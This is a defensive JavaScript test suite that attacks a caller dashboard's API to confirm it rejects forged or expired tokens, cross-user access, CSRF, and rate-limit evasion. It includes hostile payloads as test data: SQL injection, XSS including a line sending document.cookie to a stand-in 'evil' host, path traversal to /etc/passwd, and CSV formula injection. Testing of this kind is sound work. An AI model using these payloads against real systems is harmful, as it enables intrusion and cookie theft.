/* Attack suite for the caller dashboard. Each test is an attack; the assertion is the
   safe outcome. Runs against the real handlers with real signed tokens. */
import assert from "node:assert/strict";
import { beforeEach, describe, test } from "node:test";
import { onRequest as pageGuard } from "../functions/caller/_middleware.js";
import { onRequest as apiRoute } from "../functions/api/caller/[[path]].js";
import { ADMIN, AUD, ORIGIN, TEAM, addCaller, attackerKey, goodLead, installAccessFetch, makeEnv, resetCallerState, send, signJwt } from "./helpers/caller.js";
import { installInternet, net } from "./helpers/internet.js";

const PAT = "pat@gleyde.test";
const LEE = "lee@gleyde.test";
let env;
let patLead;

beforeEach(async () => {
  resetCallerState();
  installInternet();
  installAccessFetch(globalThis.fetch);
  env = makeEnv();
  await addCaller(env, PAT, "Pat");
  await addCaller(env, LEE, "Lee");
  patLead = (await send(env, "POST", "leads", { email: PAT, body: goodLead({ business: "Pat Private Client", notes: "confidential note" }) })).data.lead;
});

const ROUTES = [
  ["GET", "me"], ["GET", "today"], ["GET", "leads"], ["GET", "followups"], ["GET", "wins"], ["GET", "dnc/check?phone=5175550142"],
  ["POST", "leads"], ["POST", "check"], ["GET", "admin/stats"], ["POST", "admin/export"], ["GET", "admin/audit"],
];

describe("No valid Access token -> nothing", () => {
  for (const [method, path] of ROUTES) {
    test(`${method} /${path} without a token -> 401`, async () => {
      const r = await send(env, method, path, { token: null });
      assert.equal(r.status, 401);
      assert.ok(!JSON.stringify(r.data).includes("Pat Private"));
    });
  }
  test("token signed by an attacker's key -> 401", async () => {
    const r = await send(env, "GET", "leads", { token: await signJwt({ email: PAT }, { key: attackerKey.privateKey }) });
    assert.equal(r.status, 401);
  });
  test("tampered token (email swapped to the admin's) -> 401", async () => {
    const [h, p, s] = (await signJwt({ email: PAT })).split(".");
    const c = JSON.parse(Buffer.from(p, "base64url").toString());
    c.email = ADMIN;
    const r = await send(env, "GET", "admin/stats", { token: `${h}.${Buffer.from(JSON.stringify(c)).toString("base64url")}.${s}` });
    assert.equal(r.status, 401);
  });
  test("expired token -> 401", async () => {
    const r = await send(env, "GET", "me", { token: await signJwt({ email: PAT, exp: Math.floor(Date.now() / 1000) - 120 }) });
    assert.equal(r.status, 401);
  });
  test("valid token for a different Access app (wrong audience) -> 401", async () => {
    const r = await send(env, "GET", "me", { token: await signJwt({ email: PAT, aud: ["b".repeat(64)] }) });
    assert.equal(r.status, 401);
  });
  test("token sent as a cookie or bearer header instead of the Access header -> 401", async () => {
    const t = await signJwt({ email: PAT });
    assert.equal((await send(env, "GET", "me", { token: null, headers: { Cookie: `CF_Authorization=${t}` } })).status, 401);
    assert.equal((await send(env, "GET", "me", { token: null, headers: { Authorization: `Bearer ${t}` } })).status, 401);
  });
  test("Access not configured -> every request refused (fail closed)", async () => {
    const bare = makeEnv({ CF_ACCESS_AUD: "", CF_ACCESS_TEAM_DOMAIN: "" });
    await addCaller(bare, PAT, "Pat");
    assert.equal((await send(bare, "GET", "me", { email: PAT })).status, 503);
  });
  test("database not bound -> refused, not opened up", async () => {
    assert.equal((await send(makeEnv({ CALLER_DB: undefined }), "GET", "me", { email: PAT })).status, 503);
  });
  test("the local dev shortcut does nothing on a real hostname", async () => {
    const devEnv = makeEnv({ CALLER_DEV_EMAIL: ADMIN });
    for (const host of ["https://gleyde.com", "https://localhost.evil.com", "https://127.0.0.1.nip.io"]) {
      const res = await apiRoute({ request: new Request(`${host}/api/caller/admin/stats`, { headers: { "CF-Connecting-IP": "192.0.2.1" } }), env: devEnv });
      assert.equal(res.status, 401, host);
    }
  });
  test("a removed caller with a still-valid token is locked out", async () => {
    const id = env.CALLER_DB.rows("SELECT id FROM callers WHERE email = ?", LEE)[0].id;
    await send(env, "POST", `admin/callers/${id}/remove`, { email: ADMIN });
    assert.equal((await send(env, "GET", "leads", { email: LEE })).status, 403);
  });
});

describe("The dashboard page itself is guarded too (not only the API)", () => {
  const next = async () => new Response("<!doctype html><title>dashboard</title>", { headers: { "Content-Type": "text/html" } });
  test("no token -> 401 plain text, the page is never served", async () => {
    let served = false;
    const res = await pageGuard({ request: new Request(`${ORIGIN}/caller/`), env, next: async () => { served = true; return next(); } });
    assert.equal(res.status, 401);
    assert.equal(served, false);
    assert.match(res.headers.get("Content-Type"), /text\/plain/);
    assert.equal(res.headers.get("X-Robots-Tag"), "noindex, nofollow");
  });
  test("valid caller -> page served with noindex, no-store and the strict CSP", async () => {
    const res = await pageGuard({
      request: new Request(`${ORIGIN}/caller/`, { headers: { "Cf-Access-Jwt-Assertion": await signJwt({ email: PAT }) } }), env, next,
    });
    assert.equal(res.status, 200);
    assert.equal(res.headers.get("X-Robots-Tag"), "noindex, nofollow");
    assert.equal(res.headers.get("Cache-Control"), "private, no-store");
    const csp = res.headers.get("Content-Security-Policy");
    assert.match(csp, /default-src 'none'/);
    assert.match(csp, /script-src 'self';/);
    assert.ok(!/unsafe|https:|\*/.test(csp), csp);
    assert.equal(res.headers.get("X-Frame-Options"), "DENY");
  });
  test("signed-in stranger -> 403", async () => {
    const res = await pageGuard({ request: new Request(`${ORIGIN}/caller/`, { headers: { "Cf-Access-Jwt-Assertion": await signJwt({ email: "x@evil.com" }) } }), env, next });
    assert.equal(res.status, 403);
  });
});

describe("Callers can't reach each other's leads", () => {
  test("Lee can't read Pat's lead by id", async () => {
    const r = await send(env, "GET", `leads/${patLead.id}`, { email: LEE });
    assert.equal(r.status, 404);
    assert.ok(!JSON.stringify(r.data).includes("Pat Private"));
  });
  test("Lee's list and search never include Pat's leads", async () => {
    for (const q of ["", "Pat", "%", "_", "517", "' OR 1=1 --"]) {
      const r = await send(env, "GET", `leads?q=${encodeURIComponent(q)}`, { email: LEE });
      assert.equal(r.data.leads.length, 0, q);
    }
    const r = await send(env, "GET", "leads?mine=0&archived=1", { email: LEE }); // admin-only switches ignored
    assert.equal(r.data.leads.length, 0);
  });
  test("Lee can't overwrite Pat's lead by id", async () => {
    const r = await send(env, "POST", "leads", { email: LEE, body: goodLead({ id: patLead.id, business: "Hijacked", phone: "2125550199" }) });
    assert.equal(r.status, 404);
    assert.equal(env.CALLER_DB.rows("SELECT business FROM leads WHERE id = ?", patLead.id)[0].business, "Pat Private Client");
  });
  test("Lee can't delete Pat's notes or get email drafts for Pat's lead", async () => {
    assert.equal((await send(env, "POST", `leads/${patLead.id}/notes-delete`, { email: LEE })).status, 404);
    assert.equal((await send(env, "GET", `templates?lead=${patLead.id}`, { email: LEE })).status, 404);
    assert.equal(env.CALLER_DB.rows("SELECT notes FROM leads")[0].notes, "confidential note");
  });
  test("callers get 403 on every admin route", async () => {
    for (const [m, p] of [["GET", "admin/stats"], ["GET", "admin/audit"], ["POST", "admin/export"], ["POST", "admin/callers"], ["POST", "admin/settings"], [`DELETE`, `admin/leads/${patLead.id}`], ["POST", "admin/callers/1/remove"]]) {
      const r = await send(env, m, p, { email: PAT, body: { email: "x@y.com", first_name: "X", retention_months: 1 } });
      assert.equal(r.status, 403, `${m} ${p}`);
    }
    assert.equal(env.CALLER_DB.rows("SELECT COUNT(*) AS n FROM leads")[0].n, 1);
    assert.equal(env.CALLER_DB.rows("SELECT COUNT(*) AS n FROM audit_log")[0].n, 0);
  });
  test("a caller can't make themselves admin through any field", async () => {
    const r = await send(env, "GET", "me", { email: PAT, headers: { "X-Role": "admin" }, token: await signJwt({ email: PAT, role: "admin", groups: ["admin"] }) });
    assert.equal(r.data.user.role, "caller");
  });
});

describe("Injection in every field", () => {
  const PAYLOADS = [
    "'; DROP TABLE leads; --", "\" OR \"1\"=\"1", "1); DELETE FROM dnc; --", "Robert'); DROP TABLE callers;--",
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "{{constructor.constructor('alert(1)')()}}", "${7*7}",
    "‮gnp.exe", "%00", "../../etc/passwd", "=cmd|' /C calc'!A0",
  ];
  const TEXT_FIELDS = ["business", "contact_name", "notes", "next_step"];
  for (const field of TEXT_FIELDS) {
    test(`${field}: payloads are stored as inert text, tables survive`, async () => {
      for (const [i, p] of PAYLOADS.entries()) {
        const r = await send(env, "POST", "leads", { email: LEE, body: goodLead({ phone: `21255502${String(i).padStart(2, "0")}`, [field]: `${field === "business" ? "B " : ""}${p}` }) });
        assert.ok([200, 201].includes(r.status), `${field} ${p}: ${r.status} ${JSON.stringify(r.data)}`);
      }
      for (const t of ["leads", "callers", "dnc", "calls"]) assert.ok(env.CALLER_DB.rows(`SELECT COUNT(*) AS n FROM ${t}`)[0].n >= 0);
      assert.equal(env.CALLER_DB.rows("SELECT COUNT(*) AS n FROM callers")[0].n, 2);
      const stored = env.CALLER_DB.rows(`SELECT ${field} AS v FROM leads WHERE caller_id = (SELECT id FROM callers WHERE email = ?)`, LEE).map((r) => r.v);
      assert.ok(stored.some((v) => v.includes("DROP TABLE")), "stored verbatim as text");
      assert.ok(!stored.some((v) => v.includes("‮")), "bidi override stripped");
    });
  }
  for (const field of ["phone", "website", "industry", "grade", "outcome", "follow_up_on", "follow_up_at", "priority", "id", "duration_sec"]) {
    test(`${field}: payloads are refused`, async () => {
      for (const p of PAYLOADS) {
        const r = await send(env, "POST", "leads", { email: LEE, body: goodLead({ phone: "2125550300", [field]: p }) });
        assert.ok([400, 404, 422].includes(r.status), `${field}=${p}: ${r.status}`);
      }
    });
  }
  test("search, dnc and template parameters are parameterized / validated", async () => {
    for (const p of PAYLOADS) {
      assert.equal((await send(env, "GET", `leads?q=${encodeURIComponent(p)}`, { email: PAT })).status, 200);
      assert.equal((await send(env, "GET", `dnc/check?phone=${encodeURIComponent(p)}`, { email: PAT })).status, 422);
      assert.equal((await send(env, "GET", `templates?lead=${encodeURIComponent(p)}`, { email: PAT })).status, 400);
    }
    assert.equal(env.CALLER_DB.rows("SELECT COUNT(*) AS n FROM leads")[0].n, 1);
  });
  test("non-object JSON, prototype pollution and oversized bodies are refused", async () => {
    assert.equal((await send(env, "POST", "leads", { email: PAT, raw: "[1,2]" })).status, 400);
    assert.equal((await send(env, "POST", "leads", { email: PAT, raw: "{bad json" })).status, 400);
    await send(env, "POST", "leads", { email: PAT, raw: JSON.stringify({ ...goodLead({ phone: "2125550301" }), __proto__: { role: "admin" }, constructor: { prototype: { x: 1 } } }) });
    assert.equal({}.role, undefined);
    assert.equal((await send(env, "POST", "leads", { email: PAT, body: goodLead({ notes: "x".repeat(9000) }) })).status, 413);
  });
  test("admin inputs are validated too", async () => {
    for (const p of PAYLOADS) {
      assert.equal((await send(env, "POST", "admin/callers", { email: ADMIN, body: { email: p, first_name: "X" } })).status, 422, p);
    }
    assert.equal((await send(env, "POST", "admin/callers/1%20OR%201=1/remove", { email: ADMIN })).status, 404);
    assert.equal((await send(env, "DELETE", "admin/leads/1;DROP", { email: ADMIN })).status, 404);
  });
});

describe("Stored XSS", () => {
  test("HTML in notes comes back as the same plain string (the page renders it with textContent)", async () => {
    const xss = `<img src=x onerror="fetch('//evil/'+document.cookie)"><script>alert(1)</script>`;
    const r = await send(env, "POST", "leads", { email: PAT, body: goodLead({ phone: "2125550400", notes: xss, business: xss }) });
    assert.equal(r.data.lead.notes, xss);
    assert.match(r.headers.get("Content-Type"), /^application\/json/);
    assert.equal(r.headers.get("X-Content-Type-Options"), "nosniff");
    assert.match(r.headers.get("Content-Security-Policy"), /default-src 'none'/);
  });
});

describe("CSRF", () => {
  test("no CSRF token -> 403, nothing saved", async () => {
    const r = await send(env, "POST", "leads", { email: PAT, csrf: "", body: goodLead({ phone: "2125550500" }) });
    assert.equal(r.status, 403);
    assert.equal(env.CALLER_DB.rows("SELECT COUNT(*) AS n FROM leads")[0].n, 1);
  });
  test("forged / other user's token -> 403", async () => {
    const { csrfToken } = await import("../lib/caller/auth.js");
    for (const csrf of ["x", "A".repeat(43), await csrfToken(env, LEE)]) {
      assert.equal((await send(env, "POST", "leads", { email: PAT, csrf, body: goodLead({ phone: "2125550501" }) })).status, 403);
    }
  });
  test("cross-site origin, missing origin, or cross-site fetch metadata -> 403", async () => {
    assert.equal((await send(env, "POST", "leads", { email: PAT, origin: "https://evil.example", body: goodLead() })).status, 403);
    assert.equal((await send(env, "POST", "leads", { email: PAT, origin: null, body: goodLead() })).status, 403);
    assert.equal((await send(env, "POST", "leads", { email: PAT, headers: { "Sec-Fetch-Site": "cross-site" }, body: goodLead() })).status, 403);
  });
  test("a plain HTML form post (form-encoded, no token) -> refused", async () => {
    const r = await send(env, "POST", "leads", { email: PAT, csrf: "", headers: { "Content-Type": "application/x-www-form-urlencoded" }, raw: "business=x&phone=2125550502&outcome=no_answer" });
    assert.equal(r.status, 403);
  });
  test("even with a valid token, a non-JSON body is refused", async () => {
    const r = await send(env, "POST", "leads", { email: PAT, headers: { "Content-Type": "text/plain" }, raw: JSON.stringify(goodLead({ phone: "2125550503" })) });
    assert.equal(r.status, 415);
  });
  test("DELETE also needs the token", async () => {
    const r = await send(env, "DELETE", `admin/leads/${patLead.id}`, { email: ADMIN, csrf: "" });
    assert.equal(r.status, 403);
    assert.equal(env.CALLER_DB.rows("SELECT COUNT(*) AS n FROM leads")[0].n, 1);
  });
  test("other methods are refused", async () => {
    for (const m of ["PUT", "PATCH"]) assert.equal((await send(env, m, "leads", { email: PAT, body: {} })).status, 405);
  });
});

describe("CSV formula injection in the export", () => {
  test("hostile cell values are neutralized in the file", async () => {
    await send(env, "POST", "leads", { email: PAT, body: goodLead({ phone: "2125550600", business: "=HYPERLINK(\"http://evil\",\"x\")", contact_name: "+SUM(1)", notes: "@cmd", next_step: "-1+2" }) });
    const csv = (await send(env, "POST", "admin/export", { email: ADMIN, body: {} })).data;
    for (const evil of ["=HYPERLINK", "+SUM", "@cmd", "-1+2"]) {
      assert.ok(csv.includes(`"'${evil}`), `${evil} not neutralized`);
      assert.ok(!new RegExp(`(^|,)"?${evil.replace(/[+$()]/g, "\\$&")}`, "m").test(csv.replaceAll(`"'${evil}`, "")), evil);
    }
  });
});

describe("Security Check permission gate", () => {
  test("no tickbox -> refused before any outbound request", async () => {
    net.requests = [];
    for (const body of [{ domain: "smithrealty.com" }, { domain: "smithrealty.com", consent: "true" }, { domain: "smithrealty.com", consent: 1 }]) {
      const r = await send(env, "POST", "check", { email: PAT, body });
      assert.equal(r.status, 422);
    }
    assert.equal(net.requests.length, 0);
  });
});

describe("Rate limits can't be dodged", () => {
  test("rotating IPs doesn't reset a caller's write limit", async () => {
    let last;
    for (let i = 0; i < 61; i++) last = await send(env, "POST", "leads", { email: LEE, body: {}, ip: `192.0.2.${i}` });
    assert.equal(last.status, 429);
  });
  test("the check limit holds even with consent and different domains", async () => {
    let last;
    for (let i = 0; i < 21; i++) last = await send(env, "POST", "check", { email: LEE, body: { domain: `site${i}-gleyde-test.com`, consent: true } });
    assert.equal(last.status, 429);
  });
});

test("test kit sanity: Access settings match the token defaults", () => {
  assert.equal(AUD.length, 64);
  assert.match(TEAM, /cloudflareaccess\.com$/);
});
